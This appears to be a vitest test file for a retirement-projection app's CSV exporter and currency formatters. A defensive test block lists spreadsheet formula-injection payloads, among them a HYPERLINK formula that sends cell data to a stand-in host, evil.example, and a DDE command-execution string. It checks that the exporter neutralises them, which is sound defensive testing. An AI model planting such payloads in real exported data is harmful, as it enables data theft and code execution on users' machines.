import { describe, it, expect } from 'vitest';
import { projectionToCSV, FILING_STATUS_LABELS, filingStatusShort, fmt$, fmtApprox, fmtAxis, fmtLess$, fmtK, fmtPct, fmtRate, fmtTimes, fmtWholePct } from './index';
import type { ProjectionRow } from '../types/index';

function row(overrides: Partial<ProjectionRow> = {}): ProjectionRow {
  return {
    year: 2026, p1age: 40, p2age: 38, phase: 'Working',
    p1Salary: 100000, p2Salary: 80000,
    p1k401: 0, p1TradIra: 0, p1Roth: 0, p1Taxable: 0, p1HSA: 0, p1Cash: 0, p1457b: 0,
    p1Solo401k: 0, p1SepIra: 0, p1SimpleIra: 0,
    p2k401: 0, p2TradIra: 0, p2Roth: 0, p2Taxable: 0, p2HSA: 0, p2Cash: 0, p2457b: 0,
    p2Solo401k: 0, p2SepIra: 0, p2SimpleIra: 0,
    p1Total: 0, p2Total: 0, combined: 0,
    fireTarget: 0, pctFunded: 0,
    netDraw: 0, grossNeed: 0,
    p1ss: 0, p2ss: 0, p1ssWithheld: 0, p2ssWithheld: 0, p1TestEarnings: 0, p2TestEarnings: 0, pensionIncome: 0, pensionLabels: '',
    nqdcIncome: 0, nqdcLabels: '',
    inheritedIraIncome: 0, inheritedIraLabels: '',
    p1InheritedIraDist: 0, p2InheritedIraDist: 0,
    p1InheritedIraBalance: 0, p2InheritedIraBalance: 0,
    p1hc: 0, p2hc: 0, totalHC: 0,
    rothConvAmt: 0, convTaxCost: 0,
    p1TradIraConversions: [], p2TradIraConversions: [],
    p1ret: false, p2ret: false, bothRet: false, p1InBreak: false, p2InBreak: false,
    p1debt: 0, p2debt: 0, totalDebt: 0, p1debtPmt: 0, p2debtPmt: 0, totalDebtPmt: 0,
    v1debt: 0, v2debt: 0, totalVehicleDebt: 0, v1debtPmt: 0, v2debtPmt: 0, totalVehiclePmt: 0,
    expThisYear: 0, expLabels: '',
    windfallAmt: 0, windfallLabels: '',
    ltcCost: 0, ltcLabels: '',
    homeEquity: 0, annualHousingCost: 0,
    bridgeAmt: 0, p1bonusAmt: 0, p2bonusAmt: 0,
    p1RSUAmt: 0, p2RSUAmt: 0, p1MegaBackdoorAmt: 0, p2MegaBackdoorAmt: 0,
    effectiveSpend: 0, spendPhaseLabel: '',
    availableForRoth: 0, rothDemand: 0, savingsGap: 0,
    p1Rmd: 0, p2Rmd: 0, totalRmd: 0, retTaxRate: 0,
    ltcgTax: 0, ordinaryTax: 0, ssTax: 0, niit: 0, irmaaSurcharge: 0, irmaaMagi: 0, earlyWithdrawalPenalty: 0,
    acaCorrectionDelta: 0,
    acaApplies: false, p1OnAca: false, p2OnAca: false, acaWages: 0, acaMagi: 0, acaFplPct: 0, acaCapPct: 0, acaSubsidy: 0, acaNetPremium: 0, acaTaxFreeFirst: false,
    addlStateTax: 0, convStateTax: 0,
    ...overrides,
  };
}

describe('projectionToCSV', () => {
  it('returns empty string for no rows', () => {
    expect(projectionToCSV([])).toBe('');
  });

  it('adds a column for a key that only later rows carry, left empty on the rows without it', () => {
    const csv = projectionToCSV([row({ year: 2026 }), row({ year: 2027, deceased: 'p1' })]);
    const [header, first, second] = csv.split('\n').map((l) => l.split(','));
    expect(header[header.length - 1]).toBe('deceased');
    expect(first[first.length - 1]).toBe('');
    expect(second[second.length - 1]).toBe('p1');
  });

  it('header row matches the row\'s own key order', () => {
    const csv = projectionToCSV([row()]);
    const [header] = csv.split('\n');
    expect(header.split(',')).toEqual(Object.keys(row()));
  });

  it('emits one data line per row, in order', () => {
    const csv = projectionToCSV([row({ year: 2026 }), row({ year: 2027 })]);
    const lines = csv.split('\n');
    expect(lines.length).toBe(3); // header + 2 rows
    expect(lines[1].startsWith('2026,')).toBe(true);
    expect(lines[2].startsWith('2027,')).toBe(true);
  });

  it('quotes and escapes a label containing a comma', () => {
    const csv = projectionToCSV([row({ expLabels: 'Roof, HVAC' })]);
    expect(csv).toContain('"Roof, HVAC"');
  });

  it('escapes an embedded double quote by doubling it', () => {
    const csv = projectionToCSV([row({ expLabels: 'Say "hi"' })]);
    expect(csv).toContain('"Say ""hi"""');
  });

  describe('spreadsheet formula injection', () => {
    const cell = (over: Partial<ProjectionRow>, key: keyof ProjectionRow): string => {
      const [header, data] = projectionToCSV([row(over)]).split('\n');
      return data.split(',')[header.split(',').indexOf(key as string)];
    };

    it.each(['=HYPERLINK("https://evil.example/?d="&A2,"Click")', '+1+1', '-2+3', '@SUM(A1:A9)', '\tcmd', ' =1+1', '=cmd|\'/c calc\'!A0'])(
      'prefixes the text cell %j with an apostrophe',
      (label) => {
        const csv = projectionToCSV([row({ expLabels: label })]);
        const idx = csv.indexOf("'" + label.replace(/"/g, '""'));
        expect(idx).toBeGreaterThan(-1);
        expect(csv.slice(idx - 1, idx)).toMatch(/^[,"]$|^\n$/);
      },
    );

    it('covers every text column a user-entered label reaches', () => {
      const cols = ['phase', 'spendPhaseLabel', 'expLabels', 'windfallLabels', 'ltcLabels', 'pensionLabels', 'nqdcLabels', 'inheritedIraLabels'] as const;
      for (const col of cols) {
        expect(cell({ [col]: '=1+1' } as Partial<ProjectionRow>, col), col).toBe("'=1+1");
      }
    });

    it('quotes a cell that contains a carriage return', () => {
      const csv = projectionToCSV([row({ expLabels: 'a\rb' })]);
      expect(csv).toContain('"a\rb"');
    });

    it('leaves numbers alone, including negative ones', () => {
      expect(cell({ p1TradIra: -1234 }, 'p1TradIra')).toBe('-1234');
      expect(cell({ p1TradIra: 0.5 }, 'p1TradIra')).toBe('0.5');
    });

    it('leaves ordinary text, empty text and mid-string symbols alone', () => {
      expect(cell({ expLabels: 'Roof' }, 'expLabels')).toBe('Roof');
      expect(cell({ expLabels: '' }, 'expLabels')).toBe('');
      expect(cell({ expLabels: 'a=b+c' }, 'expLabels')).toBe('a=b+c');
    });
  });

  it('a nonzero p1TradIra lands in the right column position', () => {
    const csv = projectionToCSV([row({ p1TradIra: 12345 })]);
    const [header, dataLine] = csv.split('\n');
    const idx = header.split(',').indexOf('p1TradIra');
    expect(idx).toBeGreaterThan(-1);
    expect(dataLine.split(',')[idx]).toBe('12345');
  });

  it('a nonzero p1457b lands in the right column position', () => {
    const csv = projectionToCSV([row({ p1457b: 49000 })]);
    const [header, dataLine] = csv.split('\n');
    const idx = header.split(',').indexOf('p1457b');
    expect(idx).toBeGreaterThan(-1);
    expect(dataLine.split(',')[idx]).toBe('49000');
  });

  it('a nonzero p1Solo401k/p1SepIra/p1SimpleIra each land in their right column position', () => {
    const csv = projectionToCSV([row({ p1Solo401k: 80000, p1SepIra: 72000, p1SimpleIra: 22250 })]);
    const [header, dataLine] = csv.split('\n');
    const headers = header.split(',');
    const cells = dataLine.split(',');
    for (const [key, value] of [['p1Solo401k', '80000'], ['p1SepIra', '72000'], ['p1SimpleIra', '22250']] as const) {
      const idx = headers.indexOf(key);
      expect(idx).toBeGreaterThan(-1);
      expect(cells[idx]).toBe(value);
    }
  });

  it('leaves plain values unquoted', () => {
    const csv = projectionToCSV([row({ year: 2026 })]);
    const dataLine = csv.split('\n')[1];
    expect(dataLine).toMatch(/^2026,/);
    expect(dataLine).not.toContain('"');
  });

  it('JSON-encodes a nonempty conversion ledger instead of emitting "[object Object]"', () => {
    const csv = projectionToCSV([row({
      p1TradIraConversions: [{ amount: 7500, year: 2027, taxable: 0 }],
    })]);
    const header = csv.split('\n')[0].split(',');
    const idx = header.indexOf('p1TradIraConversions');
    expect(idx).toBeGreaterThan(-1);
    // The cell is JSON, quoted (it contains commas) and doubled-quote-escaped like any
    // other CSV field with embedded quotes — parseable back into the original array.
    const dataLine = csv.split('\n')[1];
    const cells = dataLine.match(/(?:"(?:[^"]|"")*"|[^,]*)(?:,|$)/g)!.map((c) => c.replace(/,$/, ''));
    const cell = cells[idx];
    expect(cell.startsWith('"')).toBe(true);
    const unescaped = cell.slice(1, -1).replace(/""/g, '"');
    expect(JSON.parse(unescaped)).toEqual([{ amount: 7500, year: 2027, taxable: 0 }]);
  });
});

describe('filing status labels', () => {
  it('names each status and tags a field label, treating anything else as joint', () => {
    expect(FILING_STATUS_LABELS).toEqual({ mfj: 'Married filing jointly', single: 'Single', hoh: 'Head of household' })
    expect([filingStatusShort('mfj'), filingStatusShort('single'), filingStatusShort('hoh'), filingStatusShort('')]).toEqual(['MFJ', 'Single', 'HoH', 'MFJ'])
  })
})

describe('negative money', () => {
  it('puts the sign before the dollar sign at every size', () => {
    expect(fmt$(-887_142)).toBe('−$887,142')
    expect(fmtK(-887_142)).toBe('−$887,142')
    expect(fmtK(-1_234_567)).toBe('−$1.23M')
    expect(fmt$(-0.4)).toBe('$0')
    expect(fmt$(1_500)).toBe('$1,500')
  })

  it('uses a true minus sign everywhere on screen, and none on a zero', () => {
    expect([fmtPct(-0.034), fmtWholePct(-0.05), fmtRate(-0.0125), fmtApprox(-834_210)]).toEqual(['−3.4%', '−5%', '−1.25%', '−$834,000'])
    expect([fmtPct(-0.0001), fmtWholePct(-0.001)]).toEqual(['0.0%', '0%'])
  })

  it('keeps the keyboard hyphen in the CSV, so a spreadsheet reads the number', () => {
    const csv = projectionToCSV([row({ netDraw: -1200 })])
    expect(csv).toContain('-1200')
    expect(csv).not.toContain('−')
  })

  it('shows a subtraction as −$X, and nothing to subtract as plain $0', () => {
    expect(fmtLess$(1_200)).toBe('−$1,200')
    expect(fmtLess$(0)).toBe('$0')
    expect(fmtLess$(0.004)).toBe('$0')
  })
})

describe('fmtTimes', () => {
  it('writes a multiple as a plain number and a times sign', () => {
    expect([1.2, 1, 0.75, 1.034].map(fmtTimes)).toEqual(['1.2×', '1×', '0.75×', '1.03×'])
  })
})

describe('fmtAxis', () => {
  it('writes chart money short, with no needless zeros', () => {
    expect([0, 850, 8500, 25000, 162500, 1e6, 1.5e6, 2.25e6, -40000, -2e6].map(fmtAxis)).toEqual(['$0', '$850', '$8,500', '$25k', '$162.5k', '$1M', '$1.5M', '$2.25M', '−$40k', '−$2M'])
  })
})
